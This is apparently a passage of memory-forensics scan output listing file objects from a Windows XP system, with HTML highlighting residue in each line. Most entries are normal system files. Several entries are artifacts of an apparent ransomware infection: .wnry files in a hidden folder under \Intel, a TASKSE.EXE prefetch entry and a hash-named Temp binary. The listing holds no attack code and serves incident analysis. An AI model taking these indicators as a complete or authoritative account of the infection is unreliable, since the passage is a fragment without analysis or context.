0x2227d20	\WINDOWS\system32\powrprof<span class="token punctuation">.</span>dll	112
0x2228668	\WINDOWS\system32\cscui<span class="token punctuation">.</span>dll	112
0x2228eb8	\WINDOWS\system32\atl<span class="token punctuation">.</span>dll	112
0x2229158	\WINDOWS\system	112
0x2229320	\WINDOWS\system32\ctfmon<span class="token punctuation">.</span>exe	112
0x22293d8	\WINDOWS\system32\logonui<span class="token punctuation">.</span>exe	112
0x2229748	\Intel\ivecuqmanpnirkt615\msg\m_vietnamese<span class="token punctuation">.</span>wnry	112
0x22298d8	\WINDOWS\system32\eappcfg<span class="token punctuation">.</span>dll	112
0x2229c28	\WINDOWS\system32\tspkg<span class="token punctuation">.</span>dll	112
0x222a028	\Endpoint	112
0x222a4d0	\WINDOWS\system32\mswsock<span class="token punctuation">.</span>dll	112
0x222a8f8	\WINDOWS\system32\rtutils<span class="token punctuation">.</span>dll	112
0x222ad20	\WINDOWS\system32\wlnotify<span class="token punctuation">.</span>dll	112
0x222b220	\WINDOWS\system32\dimsntfy<span class="token punctuation">.</span>dll	112
0x222b648	\WINDOWS\system32\cscdll<span class="token punctuation">.</span>dll	112
0x222ba90	\WINDOWS\system32\oleacc<span class="token punctuation">.</span>dll	112
0x222bc68	\WINDOWS\system32\ega<span class="token punctuation">.</span><span class="token function">cpi</span>	112
0x222beb8	\WINDOWS\system32\msimg32<span class="token punctuation">.</span>dll	112
0x222c320	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Accessories\System Tools\Backup<span class="token punctuation">.</span>lnk	112
0x222c3d8	\WINDOWS\system32\rasadhlp<span class="token punctuation">.</span>dll	112
0x222c800	\WINDOWS\system32\winrnr<span class="token punctuation">.</span>dll	112
0x222d028	\WINDOWS\system32\muweb<span class="token punctuation">.</span>dll	112
0x222d4b0	\WINDOWS\system32\clbcatq<span class="token punctuation">.</span>dll	112
0x222d8f8	\WINDOWS\system32\wzcsvc<span class="token punctuation">.</span>dll	112
0x222dd20	\WINDOWS\system32\eventlog<span class="token punctuation">.</span>dll	112
0x222e340	\WINDOWS\system32\dbghelp<span class="token punctuation">.</span>dll	112
0x222e800	\WINDOWS\system32\dnsapi<span class="token punctuation">.</span>dll	112
0x222ec08	\WINDOWS\system32\wshtcpip<span class="token punctuation">.</span>dll	112
0x222f028	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Games\desktop<span class="token punctuation">.</span>ini	112
0x222f4b0	\WINDOWS\system32\dot3api<span class="token punctuation">.</span>dll	112
0x222f8d8	\WINDOWS\system32\hnetcfg<span class="token punctuation">.</span>dll	112
0x222fc10	\Documents and Settings\LocalService\Local Settings\History\History<span class="token punctuation">.</span>IE5\index<span class="token punctuation">.</span>dat	112
0x2230668	\WINDOWS\system32\wmi<span class="token punctuation">.</span>dll	112
0x2230ab0	\WINDOWS\system32\eapolqec<span class="token punctuation">.</span>dll	112
0x2230eb8	\WINDOWS\system32\qutil<span class="token punctuation">.</span>dll	112
0x2231158	\WINDOWS\msagent	112
0x22313d8	\WINDOWS\system32\esent<span class="token punctuation">.</span>dll	112
0x22316b0	\System Volume Information\_restore<span class="token punctuation">{</span>915C6505-6DED-4903-B727-F8B5C05262FF<span class="token punctuation">}</span>\drivetable<span class="token punctuation">.</span>txt	112
0x2231800	\WINDOWS\system32\xpsp2res<span class="token punctuation">.</span>dll	112
0x2231c28	\WINDOWS\system32\rpcss<span class="token punctuation">.</span>dll	112
0x2232418	\Intel\ivecuqmanpnirkt615\msg\m_swedish<span class="token punctuation">.</span>wnry	112
0x22324d0	\WINDOWS\system32\ntmarta<span class="token punctuation">.</span>dll	112
0x22328f8	\WINDOWS\system32\svchost<span class="token punctuation">.</span>exe	112
0x2232d20	\WINDOWS\system32\scecli<span class="token punctuation">.</span>dll	112
0x2232f28	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Administrative Tools\Computer Management<span class="token punctuation">.</span>lnk	112
0x2233240	\WINDOWS\system32\wtsapi32<span class="token punctuation">.</span>dll	112
0x2233518	\WINDOWS\system32\wbem\Repository\<span class="token variable">$WinMgmt</span><span class="token punctuation">.</span>CFG	112
0x2233668	\WINDOWS\system32\winscard<span class="token punctuation">.</span>dll	112
0x2233d20	\WINDOWS\system32\ntdsapi<span class="token punctuation">.</span>dll	112
0x2233f18	\Intel\ivecuqmanpnirkt615	112
0x2234028	\WINDOWS\system32\drprov<span class="token punctuation">.</span>dll	112
0x22345c0	\WINDOWS\system32\attrib<span class="token punctuation">.</span>exe	112
0x2234688	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Games\Spider Solitaire<span class="token punctuation">.</span>lnk	112
0x2234808	\WINDOWS\system32\rundll32<span class="token punctuation">.</span>exe	112
0x2234b68	\WINDOWS\system32\cryptsvc<span class="token punctuation">.</span>dll	112
0x2234f90	\WINDOWS\system32\webclnt<span class="token punctuation">.</span>dll	112
0x22354b0	\WINDOWS\system32\midimap<span class="token punctuation">.</span>dll	112
0x22358d8	\WINDOWS\system32\msacm32<span class="token punctuation">.</span>drv	112
0x2235e00	\Documents and Settings\donny\Local Settings\Temp\24d004a104d4d54034dbcffc2a4b19a11f39008a575aa614ea04703480b1022c<span class="token punctuation">.</span>bin	112
0x2235f90	\WINDOWS\system32\wdmaud<span class="token punctuation">.</span>drv	112
0x2236320	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Accessories\Internet Browser Choice<span class="token punctuation">.</span>lnk	112
0x22364b0	\WINDOWS\system32\wkssvc<span class="token punctuation">.</span>dll	112
0x22368d8	\WINDOWS\system32\audiosrv<span class="token punctuation">.</span>dll	112
0x2236d78	\WINDOWS\Prefetch\TASKSE<span class="token punctuation">.</span>EXE-02A1B304<span class="token punctuation">.</span>pf	112
0x2236f90	\WINDOWS\system32\spoolsv<span class="token punctuation">.</span>exe	112
0x2237158	\WINDOWS\msagent\intl	112
0x2237320	\WINDOWS\system32\shell32<span class="token punctuation">.</span>dll	112
0x22374b0	\WINDOWS\system32\msidle<span class="token punctuation">.</span>dll	112
0x22378d8	\WINDOWS\system32\schedsvc<span class="token punctuation">.</span>dll	112
0x2238028	\Documents and Settings\donny\NetHood	112
0x2238758	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202	112
0x22389d0	\WINDOWS\system32\wbem\wmisvc<span class="token punctuation">.</span>dll	112
0x2238df8	\<span class="token variable">$Directory</span>	112
0x2238ef8	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Accessories\WordPad<span class="token punctuation">.</span>lnk	112
0x2238f90	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Accessories\Remote Desktop Connection<span class="token punctuation">.</span>lnk	112
0x2239028	\WINDOWS\system32\ulib<span class="token punctuation">.</span>dll	112
0x2239668	\WINDOWS\system32\msv1_0<span class="token punctuation">.</span>dll	112
0x2239f90	\WINDOWS\system32\desk<span class="token punctuation">.</span>cpl	112
0x223a320	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202	112
0x223a4b0	\WINDOWS\system32\shdocvw<span class="token punctuation">.</span>dll	112
0x223a8d8	\WINDOWS\system32\wzcsapi<span class="token punctuation">.</span>dll	112
0x223ab70	\WINDOWS\system32\rasmans<span class="token punctuation">.</span>dll	112
0x223ad00	\WINDOWS\system32\eappprxy<span class="token punctuation">.</span>dll	112
0x223b028	\System Volume Information\_restore<span class="token punctuation">{</span>915C6505-6DED-4903-B727-F8B5C05262FF<span class="token punctuation">}</span>\RP3\<span class="token function">rp</span><span class="token punctuation">.</span>log	112
0x223b320	\Documents and Settings\donny\<span class="token function">Start</span> Menu\Programs\Accessories\System Tools\Internet Explorer <span class="token punctuation">(</span>No <span class="token function">Add-ons</span><span class="token punctuation">)</span><span class="token punctuation">.</span>lnk	112
0x223b4d0	\WINDOWS\system32\dpcdll<span class="token punctuation">.</span>dll	112
0x223b9d0	\WINDOWS\system32\vssapi<span class="token punctuation">.</span>dll	112
0x223bad0	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202	112
0x223bdf8	\WINDOWS\system32\netshell<span class="token punctuation">.</span>dll	112
0x223c478	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Accessories\Communications\Network Setup Wizard<span class="token punctuation">.</span>lnk	112
0x223c518	\WINDOWS\system32\comres<span class="token punctuation">.</span>dll	112
0x223c5b0	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202	112
0x223c740	\WINDOWS\system32\tapi32<span class="token punctuation">.</span>dll	112
0x223c8a0	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Accessories\Communications\HyperTerminal<span class="token punctuation">.</span>lnk	112
0x223cb68	\WINDOWS\system32\rasman<span class="token punctuation">.</span>dll	112
0x223cf90	\WINDOWS\system32\termsrv<span class="token punctuation">.</span>dll	112
0x223d8d8	\WINDOWS\system32\wbem\ncprov<span class="token punctuation">.</span>dll	112
0x223dd00	\WINDOWS\system32\wuapi<span class="token punctuation">.</span>dll	112
0x223e028	\Documents and Settings\donny\<span class="token function">Start</span> Menu\Programs\Accessories\Accessibility\On-Screen Keyboard<span class="token punctuation">.</span>lnk	112
0x223e3e8	\<span class="token variable">$Directory</span>	112
0x223e5a8	\WINDOWS\system32\onex<span class="token punctuation">.</span>dll	112
0x223e9d0	\WINDOWS\system32\dot3dlg<span class="token punctuation">.</span>dll	112
0x223edf8	\WINDOWS\system32\credui<span class="token punctuation">.</span>dll	112
0x223fb68	\WINDOWS\explorer<span class="token punctuation">.</span>exe	112
0x223ff90	\WINDOWS\system32\raschap<span class="token punctuation">.</span>dll	112
0x22404b0	\WINDOWS\system32\riched20<span class="token punctuation">.</span>dll	112
0x2240800	\WINDOWS\system32\dssenh<span class="token punctuation">.</span>dll	112
0x2240c08	\WINDOWS\system32\wuauclt<span class="token punctuation">.</span>exe	112
0x2240f90	\<span class="token variable">$Directory</span>	112
0x22415a8	\WINDOWS\system32\browseui<span class="token punctuation">.</span>dll	112
0x2241708	\DAV RPC SERVICE	112
0x2241d00	\WINDOWS\system32\wbem\wbemprox<span class="token punctuation">.</span>dll	112
0x2242240	\WINDOWS\system32\msi<span class="token punctuation">.</span>dll	112
0x2242478	\Documents and Settings\donny\<span class="token function">Start</span> Menu\Programs\Accessories\Windows Explorer<span class="token punctuation">.</span>lnk	112
0x2242648	\WINDOWS\system32\colbact<span class="token punctuation">.</span>dll	112
0x22428a0	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Accessories\Paint<span class="token punctuation">.</span>lnk	112
0x2242a90	\WINDOWS\system32\comsvcs<span class="token punctuation">.</span>dll	112
0x2242c10	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\7-Zip\7-Zip Help<span class="token punctuation">.</span>lnk	112
0x2242d40	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Accessories\System Tools\Disk Defragmenter<span class="token punctuation">.</span>lnk	112
0x2242dd8	\Documents and Settings\donny\<span class="token function">Start</span> Menu\desktop<span class="token punctuation">.</span>ini	112
0x2242eb8	\WINDOWS\system32\wbem\wbemcons<span class="token punctuation">.</span>dll	112
0x2243320	\WINDOWS\system32\sysmon<span class="token punctuation">.</span>ocx	112
0x22434b0	\WINDOWS\system32\msutb<span class="token punctuation">.</span>dll	112
0x2243d00	\WINDOWS\system32\actxprxy<span class="token punctuation">.</span>dll	112
0x2244648	\WINDOWS\system32\icaapi<span class="token punctuation">.</span>dll	112
0x2244a70	\WINDOWS\system32\mstlsapi<span class="token punctuation">.</span>dll	112
0x2244bd8	\Endpoint	112
0x22453d8	\WINDOWS\system32\tcpmon<span class="token punctuation">.</span>dll	112
0x22456e0	\Intel\ivecuqmanpnirkt615	112
0x2245800	\WINDOWS\system32\wbem\repdrvfs<span class="token punctuation">.</span>dll	112
0x2245d00	\<span class="token variable">$Directory</span>	112
0x2246028	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Accessories\Entertainment\Sound Recorder<span class="token punctuation">.</span>lnk	112
0x22464b0	\WINDOWS\system32\wbem\wmiutils<span class="token punctuation">.</span>dll	112
0x22468f8	\WINDOWS\system32\wbem\wbemsvc<span class="token punctuation">.</span>dll	112
0x2246a88	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\<span class="token function">Set</span> Program Access and Defaults<span class="token punctuation">.</span>lnk	112
0x2246c68	\<span class="token variable">$Directory</span>	112
0x2246d20	\WINDOWS\system32\winhttp<span class="token punctuation">.</span>dll	112
0x2246f90	\trkwks	112
0x22473f0	\Documents and Settings\donny\<span class="token function">Start</span> Menu\Programs\Windows Media Player<span class="token punctuation">.</span>lnk	112
0x2247488	\WINDOWS\system32	112
0x22475c0	\Program Files\Internet Explorer\IEXPLORE<span class="token punctuation">.</span>EXE	112
0x2247840	\WINDOWS\system32\sndvol32<span class="token punctuation">.</span>exe	112
0x2247a90	\WINDOWS\system32\wuaueng<span class="token punctuation">.</span>dll	112
0x2247ca0	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Games\Internet Backgammon<span class="token punctuation">.</span>lnk	112
0x2247e70	\WINDOWS\system32\wbem\Repository\FS\INDEX<span class="token punctuation">.</span>MAP	112
0x2247f08	\WINDOWS\system32\wbem\Repository\FS\MAPPING<span class="token punctuation">.</span>VER	112
0x2248028	\WINDOWS\Media\Windows XP Startup<span class="token punctuation">.</span>wav	112
0x2248b08	\WINDOWS\system32\wbem\Repository\FS\MAPPING2<span class="token punctuation">.</span>MAP	112
0x2248ef8	\W32TIME	112
0x2248f90	\W32TIME	112
0x22490c0	\WINDOWS\system32\mshearts<span class="token punctuation">.</span>exe	112
0x2249a90	\WINDOWS\system32\wuauserv<span class="token punctuation">.</span>dll	112
0x2249eb8	\WINDOWS\system32\wbem\fastprox<span class="token punctuation">.</span>dll	112
0x224a938	\WINDOWS\system32\c_1250<span class="token punctuation">.</span>nls	112
0x224b4d0	\WINDOWS\system32\cnbjmon<span class="token punctuation">.</span>dll	112
0x224b8f8	\WINDOWS\system32\spoolss<span class="token punctuation">.</span>dll	112
0x224bd00	\WINDOWS\system32\ssdpapi<span class="token punctuation">.</span>dll	112
0x224c028	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Python 2<span class="token punctuation">.</span>7\Python <span class="token punctuation">(</span>command line<span class="token punctuation">)</span><span class="token punctuation">.</span>lnk	112
0x224c740	\WINDOWS\system32\browser<span class="token punctuation">.</span>dll	112
0x224ce98	\WINDOWS\system32\wups2<span class="token punctuation">.</span>dll	112
0x224d320	\WINDOWS\system32\wsecedit<span class="token punctuation">.</span>dll	112
0x224d3d8	\WINDOWS\system32\wups<span class="token punctuation">.</span>dll	112
0x224d800	\WINDOWS\system32\wbem\wbemess<span class="token punctuation">.</span>dll	112
0x224db70	\PIPE_EVENTROOT\CIMV2SCM EVENT PROVIDER	112
0x224dc28	\WINDOWS\system32\wbem\wmiprvsd<span class="token punctuation">.</span>dll	112
0x224e4d0	\WINDOWS\system32\mspatcha<span class="token punctuation">.</span>dll	112
0x224e708	\<span class="token variable">$Directory</span>	112
0x224e8f8	\WINDOWS\system32\cabinet<span class="token punctuation">.</span>dll	112
0x224ea80	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Games\Hearts<span class="token punctuation">.</span>lnk	112
0x224eb18	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202	112
0x224ed40	\WINDOWS\ime\SPTIP<span class="token punctuation">.</span>dll	112
0x224f240	\WINDOWS\system32\sens<span class="token punctuation">.</span>dll	112
0x224f418	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Accessories\Calculator<span class="token punctuation">.</span>lnk	112
0x224f668	\WINDOWS\system32\trkwks<span class="token punctuation">.</span>dll	112
0x224fa90	\WINDOWS\system32\srsvc<span class="token punctuation">.</span>dll	112
0x224fca8	\WINDOWS\system32\tapisrv<span class="token punctuation">.</span>dll	112
0x224fd68	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202	112
0x224fe00	\WINDOWS\system32\ntlanman<span class="token punctuation">.</span>dll	112
0x224feb8	\WINDOWS\system32\seclogon<span class="token punctuation">.</span>dll	112
0x22503d8	\WINDOWS\system32\psbase<span class="token punctuation">.</span>dll	112
0x22505b0	\WINDOWS\system32\cleanmgr<span class="token punctuation">.</span>exe	112
0x2250820	\WINDOWS\system32\wscntfy<span class="token punctuation">.</span>exe	112
0x2250c28	\WINDOWS\system32\ctfmon<span class="token punctuation">.</span>exe	112
0x22512c0	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Accessories\System Tools\Scheduled Tasks<span class="token punctuation">.</span>lnk	112
0x2251840	\Documents and Settings\donny	112
0x22518d8	\WINDOWS\system32\upnp<span class="token punctuation">.</span>dll	112
0x2251d40	\WINDOWS\system32\alg<span class="token punctuation">.</span>exe	112
0x2251f28	\WINDOWS\system32\winmine<span class="token punctuation">.</span>exe	112
0x22524d0	\WINDOWS\system32\verclsid<span class="token punctuation">.</span>exe	112
0x22528f8	\WINDOWS\system32\resutils<span class="token punctuation">.</span>dll	112
0x2252d20	\WINDOWS\system32\clusapi<span class="token punctuation">.</span>dll	112
0x2253240	\WINDOWS\system32\wbem\wbemcomn<span class="token punctuation">.</span>dll	112
0x22535b0	\WINDOWS\system32\msxml3<span class="token punctuation">.</span>dll	112
0x2253668	\WINDOWS\system32\wbem\esscli<span class="token punctuation">.</span>dll	112
0x2254028	\WINDOWS\WindowsUpdate<span class="token punctuation">.</span>log	112
0x22552f0	\WINDOWS\system32\wbem\Repository\FS\MAPPING1<span class="token punctuation">.</span>MAP	112
0x2255a60	\Documents and Settings\All Users\<span class="token function">Start</span> Menu	112
0x22562d8	\Program Files\MSN Gaming Zone\Windows\Rvsezm<span class="token punctuation">.</span>exe	112
0x2256700	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Python 2<span class="token punctuation">.</span>7\IDLE <span class="token punctuation">(</span>Python GUI<span class="token punctuation">)</span><span class="token punctuation">.</span>lnk	112
0x2256c88	\Intel\ivecuqmanpnirkt615\t<span class="token punctuation">.</span>wnry	112
0x2257b30	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202	112
0x2257f90	\net\NtControlPipe8	112
0x22586a0	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202	112
0x2258930	\WINDOWS\system32\ersvc<span class="token punctuation">.</span>dll	112
0x2258a68	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Accessories\Entertainment\desktop<span class="token punctuation">.</span>ini	112
0x2258b88	\WINDOWS\system32\wscsvc<span class="token punctuation">.</span>dll	112
0x2258eb8	\WINDOWS\system32\regsvc<span class="token punctuation">.</span>dll	112
0x2259408	\Program Files\MSN Gaming Zone\Windows\chkrzm<span class="token punctuation">.</span>exe	112
0x2259600	\WINDOWS\system32\ipnathlp<span class="token punctuation">.</span>dll	112
0x2259858	\WINDOWS\system32\localspl<span class="token punctuation">.</span>dll	112
0x2259b88	\WINDOWS\system32\ssdpsrv<span class="token punctuation">.</span>dll	112
0x2259d60	\Program Files\Windows Media Player\wmplayer<span class="token punctuation">.</span>exe	112
0x225a858	\WINDOWS\system32\rsaenh<span class="token punctuation">.</span>dll	112
0x225aba8	\WINDOWS\system32\netcfgx<span class="token punctuation">.</span>dll	112
0x225b390	\WINDOWS\system32\wsock32<span class="token punctuation">.</span>dll	112
0x225b6c0	\WINDOWS\system32\mtxclu<span class="token punctuation">.</span>dll	112
0x225b9f0	\WINDOWS\system32\wbem\wbemcore<span class="token punctuation">.</span>dll	112
0x225bba0	\Python27\DLLs\py<span class="token punctuation">.</span>ico	112
0x225ee10	\Documents and Settings\donny\NTUSER<span class="token punctuation">.</span>DAT	112
0x225ef90	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202	112
0x225f548	\WINDOWS\system32\wpa<span class="token punctuation">.</span>dbl	112
0x225fb50	\WINDOWS\system32\cfgmgr32<span class="token punctuation">.</span>dll	112
0x2262900	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202	112
0x2264808	\Program Files\NetMeeting	112
0x22648a0	\WINDOWS\pchealth\helpctr\binaries	112
0x2265a40	\WINDOWS\system32\batmeter<span class="token punctuation">.</span>dll	112
0x2277d10	\WINDOWS\system32\hid<span class="token punctuation">.</span>dll	112
0x22783f0	\WINDOWS\system<span class="token punctuation">.</span>ini	112
0x227b780	\WINDOWS\system32\wucltui<span class="token punctuation">.</span>dll	112
0x227e338	\WINDOWS\system32\pjlmon<span class="token punctuation">.</span>dll	112
0x227f950	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Accessories\Accessibility\desktop<span class="token punctuation">.</span>ini	112
0x227fb28	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202	112
0x2280478	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Administrative Tools\Services<span class="token punctuation">.</span>lnk	112
0x2280810	\WINDOWS\system32\moricons<span class="token punctuation">.</span>dll	112
0x2280b60	\Documents and Settings\donny\<span class="token function">Start</span> Menu\Programs\Accessories\Accessibility\Utility Manager<span class="token punctuation">.</span>lnk	112
0x2282728	\Documents and Settings\NetworkService\Local Settings\desktop<span class="token punctuation">.</span>ini	112
0x2282ae8	\WINDOWS\system32\rasdlg<span class="token punctuation">.</span>dll	112
0x2282f90	\net\NtControlPipe11	112
0x2284448	\net\NtControlPipe0	112
0x2285518	\net\NtControlPipe1	112
0x2285eb8	\WINDOWS\system32\msprivs<span class="token punctuation">.</span>dll	112
0x22862a0	\WINDOWS\system32\webcheck<span class="token punctuation">.</span>dll	112
0x2286460	\WINDOWS\system32\usbmon<span class="token punctuation">.</span>dll	112
0x2286cc0	\WINDOWS\system32\inetpp<span class="token punctuation">.</span>dll	112
0x2288980	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202	112
0x228af90	\WINDOWS\system32\vga<span class="token punctuation">.</span>dll	112
0x228f988	\WINDOWS\system32\authz<span class="token punctuation">.</span>dll	112
0x228faf0	\WINDOWS\system32\winlogon<span class="token punctuation">.</span>exe	112
0x228fbe0	\WINDOWS\system32\vga64k<span class="token punctuation">.</span>dll	112
0x228fcd8	\WINDOWS\system32\vga256<span class="token punctuation">.</span>dll	112
0x228fde8	\<span class="token variable">$Directory</span>	112
0x2291f38	\WINDOWS\system32\framebuf<span class="token punctuation">.</span>dll	112
0x2292c40	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202	112
0x229a308	\WINDOWS\system32	112
0x229ba88	\WINDOWS\system32\nddeapi<span class="token punctuation">.</span>dll	112
0x229e338	\<span class="token variable">$Directory</span>	112
0x229ec48	\WINDOWS\system32\winsta<span class="token punctuation">.</span>dll	112
0x229ed70	\WINDOWS\system32\setupapi<span class="token punctuation">.</span>dll	112
0x229f028	\WINDOWS\system32\sfc<span class="token punctuation">.</span>dll	112
0x229f198	\WINDOWS\system32\regapi<span class="token punctuation">.</span>dll	112
0x229f270	\WINDOWS\system32\psapi<span class="token punctuation">.</span>dll	112
0x229fa60	\WINDOWS\system32\netapi32<span class="token punctuation">.</span>dll	112
0x229ff90	\WINDOWS\system32\profmap<span class="token punctuation">.</span>dll	112
0x22a0f90	\WINDOWS\system32\msgina<span class="token punctuation">.</span>dll	112
0x22a1028	\WINDOWS\system32\lsass<span class="token punctuation">.</span>exe	112
0x22a1110	\WINDOWS\system32\MSCTFIME<span class="token punctuation">.</span>IME	112
0x22a1238	\Winsock2\CatalogChangeListener-388-0	112
0x22a1620	\WINDOWS\system32\kbdus<span class="token punctuation">.</span>dll	112
0x22a1740	\WINDOWS\system32\imm32<span class="token punctuation">.</span>dll	112
0x22a1850	\WINDOWS\system32\ws2help<span class="token punctuation">.</span>dll	112
0x22a32e8	\WINDOWS\system32\ws2_32<span class="token punctuation">.</span>dll	112
0x22a3830	\WINDOWS\system32\wintrust<span class="token punctuation">.</span>dll	112
0x22a4110	\WINDOWS\system32\services<span class="token punctuation">.</span>exe	112
0x22a50e0	\<span class="token variable">$Directory</span>	112
0x22a6d20	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Python 2<span class="token punctuation">.</span>7\Module Docs<span class="token punctuation">.</span>lnk	112
0x22a6f28	\Documents and Settings\donny\<span class="token function">Start</span> Menu\Programs\Accessories\Synchronize<span class="token punctuation">.</span>lnk	112
0x22a7148	\WINDOWS\system32\notepad<span class="token punctuation">.</span>exe	112
0x22a7340	\WINDOWS\system32\linkinfo<span class="token punctuation">.</span>dll	112
0x22a7568	\WINDOWS\Fonts\framd<span class="token punctuation">.</span>ttf	112
0x22a7b98	\WINDOWS\system32\rasdlg<span class="token punctuation">.</span>dll	112
0x22a7e60	\WINDOWS\system32\inetpp<span class="token punctuation">.</span>dll	112
0x22a8088	\WINDOWS\system32\netrap<span class="token punctuation">.</span>dll	112
0x22a82a8	\WINDOWS\system32\win32spl<span class="token punctuation">.</span>dll	112
0x22a84d8	\WINDOWS\system32\batmeter<span class="token punctuation">.</span>dll	112
0x22a86f8	\WINDOWS\system32\stobject<span class="token punctuation">.</span>dll	112
0x22a8960	\WINDOWS\system32\mlang<span class="token punctuation">.</span>dll	112
0x22a8bb8	\WINDOWS\system32\webcheck<span class="token punctuation">.</span>dll	112
0x22a8f28	\WINDOWS\Media\Windows XP Balloon<span class="token punctuation">.</span>wav	112
0x22a9150	\WINDOWS\system32\usbmon<span class="token punctuation">.</span>dll	112
0x22a9368	\WINDOWS\system32\tcpmon<span class="token punctuation">.</span>dll	112
0x22a9590	\WINDOWS\system32\pjlmon<span class="token punctuation">.</span>dll	112
0x22a9760	\WINDOWS\system32\cnbjmon<span class="token punctuation">.</span>dll	112
0x22a9930	\WINDOWS\system32\localspl<span class="token punctuation">.</span>dll	112
0x22a9be8	\WINDOWS\system32\spoolss<span class="token punctuation">.</span>dll	112
0x22a9e48	\WINDOWS\system32\ssdpsrv<span class="token punctuation">.</span>dll	112
0x22aa350	\WINDOWS\system32\drivers\disdn	112
0x22aa4e0	\WINDOWS\system32\ssdpapi<span class="token punctuation">.</span>dll	112
0x22aa728	\WINDOWS\system32\tapisrv<span class="token punctuation">.</span>dll	112
0x22aab28	\<span class="token variable">$Directory</span>	112
0x22aabc0	\WINDOWS\ime\SPTIP<span class="token punctuation">.</span>dll	112
0x22aaeb0	\WINDOWS\system32\wscntfy<span class="token punctuation">.</span>exe	112
0x22ab1e8	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Startup\desktop<span class="token punctuation">.</span>ini	112
0x22ab418	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Accessories\System Tools\Security Center<span class="token punctuation">.</span>lnk	112
0x22ab610	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Accessories\System Tools\Disk Cleanup<span class="token punctuation">.</span>lnk	112
0x22abb70	\<span class="token variable">$Directory</span>	112
0x22abe00	\WINDOWS\SoftwareDistribution\ReportingEvents<span class="token punctuation">.</span>log	112
0x22ac060	\<span class="token variable">$Directory</span>	112
0x22ac0f8	\WINDOWS\system32\en-US\ieframe<span class="token punctuation">.</span>dll<span class="token punctuation">.</span>mui	112
0x22ac450	\<span class="token variable">$Directory</span>	112
